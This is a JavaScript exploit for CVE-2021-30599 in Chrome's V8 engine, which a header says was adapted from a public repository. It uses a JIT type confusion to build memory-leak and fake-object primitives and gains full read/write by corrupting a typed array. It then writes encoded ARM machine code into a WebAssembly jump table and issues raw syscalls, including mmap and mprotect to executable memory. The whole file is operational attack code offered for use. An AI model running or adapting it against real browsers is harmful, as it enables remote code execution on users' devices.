/* CVE-2021-30599 trigger skeleton adapted from anvbis/chrome_v8_ndays (MIT, Copyright (c) 2022 Anvbis). See speaker/root/ATTRIBUTION.txt. */
(function() {
  var cvt = new ArrayBuffer(8);
  var f64 = new Float64Array(cvt);
  var u32 = new Uint32Array(cvt);
  function hex64(f) { if (typeof f !== 'number') return 'nonnum:' + typeof f; f64[0] = f; return (u32[1]>>>0).toString(16) + '_' + (u32[0]>>>0).toString(16); }

  var keepVals = new Array(32).fill(null);
  var keepNums = new Array(32).fill(1.1);
  var kv = [null,null,null], kn = [0,0,0];

  // EXACT test_iter_after_create skeleton for stage1
  function stage1(a, out) {
    let o = {c0: 0, cf: false};
    let x = ((a&5)==2)|0;
    let y = ((a&6)==1)|0;
    "a"[x];"a"[y];
    x = x + (o.cf ? "" : (2**30) - (o.c0&1)) - (2**30);
    y = y + (o.cf ? "" : (2**30) - (o.c0&1)) - (2**30);
    x = Math.min(2**32-1, x + (2**32-1)) - (2**32-1);
    y = Math.min(2**32-1, y + (2**32-1)) - (2**32-1);
    let confused = Math.max(-1,x & y);
    confused = Math.max(-1, confused);
    confused = ((0-confused)>>31);

    let z = 1 + confused;
    let evil = new Array(3 + 30 * z);
    let iter = evil.values();
    let victim = new Array(6);
    let m0 = {tag: 0x111}; let m1 = {tag: 0x222}; let m2 = {tag: 0x333}; let m3 = {tag: 0x444};
    victim[0] = m0; victim[1] = m1; victim[2] = m2; victim[3] = m3;
    keepVals[20] = victim; keepVals[21] = m0; keepVals[22] = m1;

    let r0=iter.next(), r1=iter.next(), r2=iter.next(), r3=iter.next();
    let r4=iter.next(), r5=iter.next(), r6=iter.next(), r7=iter.next();
    let r8=iter.next(), r9=iter.next(), r10=iter.next(), r11=iter.next();

    out[0] = r0.done ? 1 : 0; out[1] = r1.done ? 1 : 0; out[2] = r2.done ? 1 : 0;
    out[3] = r3.done ? 1 : 0; out[4] = r4.done ? 1 : 0; out[5] = r5.done ? 1 : 0;
    out[6] = r6.done ? 1 : 0; out[7] = r7.done ? 1 : 0; out[8] = r8.done ? 1 : 0;
    out[9] = r9.done ? 1 : 0; out[10] = r10.done ? 1 : 0; out[11] = r11.done ? 1 : 0;

    keepVals[0] = r0.value; keepVals[1] = r1.value; keepVals[2] = r2.value;
    keepVals[3] = r3.value; keepVals[4] = r4.value; keepVals[5] = r5.value;
    keepVals[6] = r6.value; keepVals[7] = r7.value; keepVals[8] = r8.value;
    keepVals[9] = r9.value; keepVals[10] = r10.value; keepVals[11] = r11.value;
    keepNums[5] = r5.value * 1;
    keepNums[6] = r6.value * 1;
    return evil.length;
  }

  function doArbRead(a, vDbl, out) {
    let o = {c0: 0, cf: false};
    let x = ((a&5)==2)|0;
    let y = ((a&6)==1)|0;
    "a"[x];"a"[y];
    x = x + (o.cf ? "" : (2**30) - (o.c0&1)) - (2**30);
    y = y + (o.cf ? "" : (2**30) - (o.c0&1)) - (2**30);
    x = Math.min(2**32-1, x + (2**32-1)) - (2**32-1);
    y = Math.min(2**32-1, y + (2**32-1)) - (2**32-1);
    let confused = Math.max(-1,x & y);
    confused = Math.max(-1, confused);
    confused = ((0-confused)>>31);
    let z = 1 + confused;
    let evil = new Array(3 + 30 * z);
    let iter = evil.values();
    let s0 = [vDbl, vDbl, vDbl, vDbl];
    let s1 = [2.2, 2.2, 2.2, 2.2];
    let s2 = [3.3, 3.3, 3.3, 3.3];
    let s3 = [4.4, 4.4, 4.4, 4.4];
    keepArr = [s0, s1, s2, s3];

    let r0=iter.next(), r1=iter.next(), r2=iter.next(), r3=iter.next(), r4=iter.next(), r5=iter.next();
    out[0] = r3.done ? 1 : 0; out[1] = r5.done ? 1 : 0;
    out[2] = r5.value * 1;
    return evil.length;
  }
  var keepArr = null;

  for (let i = 0; i < 4e4; i++) { stage1(0, new Array(12).fill(0)); doArbRead(0, 0, new Array(4).fill(0)); }
  let l1 = stage1(3, new Array(12).fill(0));
  report('stage1', 'len=' + l1 + ' kn5=' + hex64(keepNums[5]) + ' kn6=' + hex64(keepNums[6]));
  f64[0] = keepNums[5];
  let lo5 = u32[0] >>> 0;
  report('root-cand', 'lo5=0x' + lo5.toString(16));
  if (lo5 & 1) {
    let rootAddr = (lo5 - 1) >>> 0;
    var outR = new Array(4).fill(0);
    var outR = new Array(4).fill(0);
    const P2_52 = 2.220446049250313e-16;
    function makeVDbl(A) {
      let V = (A - 4 + 4294967296) % 4294967296; // V = A - 4 (mod 2^32), even if A mult of 4
      V = V + 1; // V = A - 3 -> odd! Check (V & ~1) + 4 = A
      // V odd -> V_untag = V - 1 = A - 4 -> +4 = A
      if (V >= 4294967296) V -= 4294967296;
      return 1 + V * P2_52;
    }
    // warm doArbRead with non-integer vDbl values
    for (let i = 0; i < 3e4; i++) doArbRead(0, 1.0000001234567 + (i % 7) * 1e-12, outR);
    report('doArbRead-warmed', 'ok');
    for (const off of [0, 16, 32, -16]) {
      let A = (rootAddr + off) >>> 0;
      let vd = makeVDbl(A);
      let lr = doArbRead(3, vd, outR);
      report('read-off' + off, 'len=' + lr + ' done=' + outR[0] + ',' + outR[1] + ' hex=' + hex64(outR[2]));
    }
  }
  // ---- STABLE 4GB R/W + WASM RWX ----
  function mkF(lo, hi) { u32[0] = lo >>> 0; u32[1] = hi >>> 0; return f64[0]; }
  var numsA = new Array(28).fill(1.1);
  var globalV = null;
  var gArrT = [1.2345, 2.3456, 3.4567, 4.5678];
  var fakeStorage = [1.1, 2.2, 3.3, 4.4];
  var arTmp = new Array(4).fill(0);
  var lastLo = 0, lastHi = 0;
  var rootLo = lo5;

  function doReadLH(A) {
    doArbRead(3, makeVDbl(A), arTmp);
    f64[0] = arTmp[2];
    lastLo = u32[0] >>> 0;
    lastHi = u32[1] >>> 0;
  }

  function leakHolder(a, nums, obj) {
    let o = {c0: 0, cf: false};
    let x = ((a&5)==2)|0;
    let y = ((a&6)==1)|0;
    "a"[x];"a"[y];
    x = x + (o.cf ? "" : (2**30) - (o.c0&1)) - (2**30);
    y = y + (o.cf ? "" : (2**30) - (o.c0&1)) - (2**30);
    x = Math.min(2**32-1, x + (2**32-1)) - (2**32-1);
    y = Math.min(2**32-1, y + (2**32-1)) - (2**32-1);
    let confused = Math.max(-1,x & y);
    confused = Math.max(-1, confused);
    confused = ((0-confused)>>31);
    let z = 1 + confused;
    let evil = new Array(3 + 30 * z);
    let iter = evil.values();
    let inner = [obj, obj, obj, obj, obj];
    let vA = [inner,inner,inner,inner,inner,inner,inner,inner,inner,inner,inner,inner,inner,inner,inner,inner,inner,inner,inner,inner,inner,inner,inner,inner];
    let r0=iter.next(),r1=iter.next(),r2=iter.next(),r3=iter.next(),r4=iter.next(),r5=iter.next(),r6=iter.next(),r7=iter.next(),r8=iter.next(),r9=iter.next(),r10=iter.next(),r11=iter.next(),r12=iter.next(),r13=iter.next(),r14=iter.next(),r15=iter.next(),r16=iter.next(),r17=iter.next(),r18=iter.next(),r19=iter.next(),r20=iter.next(),r21=iter.next(),r22=iter.next(),r23=iter.next();
    globalV = [vA, inner];
nums[0]=r0.value*1;nums[1]=r1.value*1;nums[2]=r2.value*1;nums[3]=r3.value*1;nums[4]=r4.value*1;nums[5]=r5.value*1;nums[6]=r6.value*1;nums[7]=r7.value*1;nums[8]=r8.value*1;nums[9]=r9.value*1;nums[10]=r10.value*1;nums[11]=r11.value*1;nums[12]=r12.value*1;nums[13]=r13.value*1;nums[14]=r14.value*1;nums[15]=r15.value*1;nums[16]=r16.value*1;nums[17]=r17.value*1;nums[18]=r18.value*1;nums[19]=r19.value*1;nums[20]=r20.value*1;nums[21]=r21.value*1;nums[22]=r22.value*1;nums[23]=r23.value*1;
    nums[24]=r3.done?1:0; nums[25]=r23.done?1:0;
    return evil.length;
  }

  var fakeBox = [null, null, null, null];
  function doFakeObj(a, vDbl, outBox) {
    let o = {c0: 0, cf: false};
    let x = ((a&5)==2)|0;
    let y = ((a&6)==1)|0;
    "a"[x];"a"[y];
    x = x + (o.cf ? "" : (2**30) - (o.c0&1)) - (2**30);
    y = y + (o.cf ? "" : (2**30) - (o.c0&1)) - (2**30);
    x = Math.min(2**32-1, x + (2**32-1)) - (2**32-1);
    y = Math.min(2**32-1, y + (2**32-1)) - (2**32-1);
    let confused = Math.max(-1,x & y);
    confused = Math.max(-1, confused);
    confused = ((0-confused)>>31);
    let z = 1 + confused;
    let evil = new Array(3 + 30 * z);
    let iter = evil.values();
    let s0 = [vDbl, vDbl, vDbl, vDbl];
    let s1 = [2.2, 2.2, 2.2, 2.2];
    let s2 = [3.3, 3.3, 3.3, 3.3];
    let s3 = [4.4, 4.4, 4.4, 4.4];
    keepArr = [s0, s1, s2, s3];

    let r0=iter.next(), r1=iter.next(), r2=iter.next(), r3=iter.next(), r4=iter.next(), r5=iter.next();
    outBox[0] = r5.value;
    return evil.length;
  }

  var rwU32 = new Uint32Array(1024); // 4KB -> off-heap backing store
  var gArrDummy = [9.9, 8.8];
  for (let i = 0; i < 4e4; i++) {
    leakHolder(0, numsA, gArrDummy);
    doFakeObj(0, 1.0000001234567 + (i % 7) * 1e-12, fakeBox);
  }

  function addrofObj(obj) {
    for (let attempt = 0; attempt < 8; attempt++) {
      leakHolder(3, numsA, obj);
      let uniq = {};
      for (let i = 0; i < 24; i++) {
        f64[0] = numsA[i];
        let lo = u32[0] >>> 0, hi = u32[1] >>> 0;
        if (lo === rootLo && (hi & 1) === 1 && hi > 0x10000 && !uniq[hi]) {
          uniq[hi] = 1;
          let eU = (hi - 1) >>> 0;
          doReadLH(eU);
          if (lastHi !== 10) continue;
          doReadLH((eU + 8) >>> 0);
          if (lastLo === lastHi && (lastLo & 1) === 1 && lastLo > 0x10000) {
            return lastLo;
          }
        }
      }
    }
    return 0;
  }

  let S_g = addrofObj(gArrT) & ~1;
  doReadLH(S_g);
  let pdMap = lastLo;
  let S_fs = addrofObj(fakeStorage) & ~1;
  doReadLH((S_fs + 8) >>> 0);
  let E_fs = lastLo;
  let E_fsU = (E_fs - 1) >>> 0;
  let F = (E_fsU + 8) >>> 0;
  let F_tag = (F + 1) >>> 0;
  fakeStorage[0] = mkF(pdMap, rootLo);
  fakeStorage[1] = mkF(F_tag, 0x20000000);
  doFakeObj(3, makeVDbl((F_tag + 3) >>> 0), fakeBox);
  var fakeArr = fakeBox[0];

  function arbReadD(A) {
    fakeStorage[1] = mkF(((A - 7) >>> 0), 0x20000000);
    return fakeArr[0];
  }
  function arbWriteD(A, d) {
    fakeStorage[1] = mkF(((A - 7) >>> 0), 0x20000000);
    fakeArr[0] = d;
  }
  function write32F(A, v) {
    let Aa = (A & ~7) >>> 0;
    f64[0] = arbReadD(Aa);
    if (A & 4) u32[1] = v >>> 0; else u32[0] = v >>> 0;
    arbWriteD(Aa, f64[0]);
  }

  let S_rw = addrofObj(rwU32) & ~1;
  doReadLH((S_rw + 16) >>> 0);
  let bo = lastLo, blen = lastHi;
  doReadLH((S_rw + 24) >>> 0);
  let tlen = lastLo, extP = lastHi;
  doReadLH((S_rw + 32) >>> 0);
  let baseP = lastLo;
  report('rw-raw-hdr', 'byte_off=0x' + bo.toString(16) + ' byte_len=0x' + blen.toString(16) + ' len=0x' + tlen.toString(16) + ' extP=0x' + extP.toString(16) + ' baseP=0x' + baseP.toString(16));

  write32F((S_rw + 20) >>> 0, 0xffffffff); // byte_length
  write32F((S_rw + 24) >>> 0, 0xffffffff); // length
  write32F((S_rw + 32) >>> 0, 0);          // base_pointer = Smi 0
  write32F((S_rw + 28) >>> 0, 0);          // external_pointer = 0

  function r32(A) { return rwU32[(A >>> 2)] >>> 0; }
  function w32(A, v) { rwU32[(A >>> 2)] = v >>> 0; }

  report('check-rw-r32', 'r32(S_g)=0x' + r32(S_g).toString(16) + ' pdMap=0x' + pdMap.toString(16));
  // Test rw write on gArrT[0]
  let E_gU = (r32((S_g + 8) >>> 0) - 1) >>> 0;
  w32((E_gU + 8) >>> 0, 0x00000000);
  w32((E_gU + 12) >>> 0, 0x40220000); // 10.0 = 0x4022000000000000 (lo=0, hi=0x40220000)
  report('check-rw-w32', 'gArrT[0]=' + gArrT[0] + ' (expect 10)');

  // GC hygiene: clear stage1/OOB and fake-array roots now that rwU32 4GB R/W is active.
  // addrofObj uses only leakHolder (globalV, numsA) and doReadLH (doArbRead -> keepArr, arTmp), NOT keepVals/fakeArr/fakeStorage.
  fakeArr = null;
  fakeBox[0] = null;
  fakeStorage[0] = 1.1;
  fakeStorage[1] = 2.2;
  for (var gci = 0; gci < keepVals.length; gci++) keepVals[gci] = null;
  globalV = null;

  var wasmBytes = new Uint8Array([
    0x00,0x61,0x73,0x6d,0x01,0x00,0x00,0x00,
    0x01,0x05,0x01,0x60,0x00,0x01,0x7f,
    0x03,0x02,0x01,0x00,
    0x07,0x08,0x01,0x04,0x6d,0x61,0x69,0x6e,0x00,0x00,
    0x0a,0x06,0x01,0x04,0x00,0x41,0x2a,0x0b
  ]);
  function mustAddrof(obj) {
    for (var k = 0; k < 50; k++) {
      var a = addrofObj(obj);
      if (a > 0x10000 && (a & 1) === 1) return a;
    }
    report('FATAL-addrof', 'failed');
    return 0;
  }
  var inst = new WebAssembly.Instance(new WebAssembly.Module(wasmBytes));
  var wmain = inst.exports.main;
  var S_inst = mustAddrof(inst) & ~1;
  var jt = r32((S_inst + 64) >>> 0) >>> 0;
  if (jt < 0x10000) { report('FATAL-jt', 'jt=0x'+jt.toString(16)); throw new Error('bad jt'); }

  var sysWords = [3912060912, 3796750340, 3796877328, 3800878081, 3852234752, 3852206084, 3852210184, 3852214284, 3852218384, 3852222484, 3852226584, 4009754624, 3851157532, 3808494132, 3800944644, 3904737264];
  var callWords = [3912057328, 3785392141, 3821916175, 3796750352, 3852451908, 3852230676, 3851247616, 3852230680, 3851247620, 3852230684, 3851247624, 3852230688, 3851247628, 3852222464, 3852206084, 3852210184, 3852214284, 3852218384, 3778019124, 3785412616, 3852451844, 3851157532, 3904733680, 3735928559];
  var CALL_LIT_IDX = 23;
  var sigWords = [3852451904, 3818926081, 3851169792, 3851550812, 3843035140, 3852451888, 3780182028, 167772164, 3851423744, 3780182028, 436207617, 3800039428, 3850502236, 3823108133, 3850502176, 3778019102, 3818942637, 4009754624, 0, 4009754624];
  var outA = (jt + 0x100) >>> 0;
  var outB = (jt + 0x200) >>> 0;

  function writeJtWords(ws) {
    for (var i = 0; i < ws.length; i++) w32((jt + i*4) >>> 0, ws[i]);
  }
  writeJtWords(sysWords);

  function sysCall(nr, a0, a1, a2, a3, a4, a5) {
    w32(outA, nr >>> 0);
    w32((outA + 4) >>> 0, (a0 || 0) >>> 0);
    w32((outA + 8) >>> 0, (a1 || 0) >>> 0);
    w32((outA + 12) >>> 0, (a2 || 0) >>> 0);
    w32((outA + 16) >>> 0, (a3 || 0) >>> 0);
    w32((outA + 20) >>> 0, (a4 || 0) >>> 0);
    w32((outA + 24) >>> 0, (a5 || 0) >>> 0);
    wmain();
    return r32((outA + 28) >>> 0) | 0;
  }

  var MEM = sysCall(192, 0, 0x200000, 3, 0x22, -1, 0) >>> 0;
  sysCall(125, MEM, 0x200000, 7, 0, 0, 0);
  var CMEM = sysCall(192, 0, 0x800000, 3, 0x22, -1, 0) >>> 0;
  sysCall(125, CMEM, 0x800000, 7, 0, 0, 0);
  for (var i = 0; i < sigWords.length; i++) w32((MEM + i*4) >>> 0, sigWords[i]);
  var sigMarker = (MEM + 0x19000) >>> 0;
  w32((MEM + 72) >>> 0, sigMarker);
  var sigRestorer = (MEM + 64) >>> 0;
  var actBuf = (MEM + 0x19100) >>> 0;
  w32(actBuf, MEM >>> 0);
  w32((actBuf+4) >>> 0, 0x04000004);
  w32((actBuf+8) >>> 0, sigRestorer);
  w32((actBuf+12) >>> 0, 0); w32((actBuf+16) >>> 0, 0);
  var sigRc = sysCall(174, 31, actBuf, 0, 8, 0, 0);

  function sysCallS(nr, a0, a1, a2, a3, a4, a5) {
    w32(sigMarker, 0);
    var r = sysCall(nr, a0||0, a1||0, a2||0, a3||0, a4||0, a5||0);
    return (r32(sigMarker) ? 'T' : 'K') + ':' + r;
  }

  function callArm(fn, a0, a1, a2, a3, a4, a5, a6, a7) {
    writeJtWords(callWords);
    w32((jt + CALL_LIT_IDX*4) >>> 0, outB);
    w32(outB, fn >>> 0);
    w32((outB+4) >>> 0, (a0||0) >>> 0);
    w32((outB+8) >>> 0, (a1||0) >>> 0);
    w32((outB+12) >>> 0, (a2||0) >>> 0);
    w32((outB+16) >>> 0, (a3||0) >>> 0);
    w32((outB+20) >>> 0, (a4||0) >>> 0);
    w32((outB+24) >>> 0, (a5||0) >>> 0);
    w32((outB+28) >>> 0, (a6||0) >>> 0);
    w32((outB+32) >>> 0, (a7||0) >>> 0);
    var rv = wmain();
    writeJtWords(sysWords);
    return rv | 0;
  }

  report('prelude-ready', 'sigRc=' + sigRc + ' MEM=0x' + MEM.toString(16) + ' jt=0x' + jt.toString(16) + ' uid=' + sysCall(24) + ' testTrap=' + sysCallS(295, 999, 1, 17, 0, 0, 0));
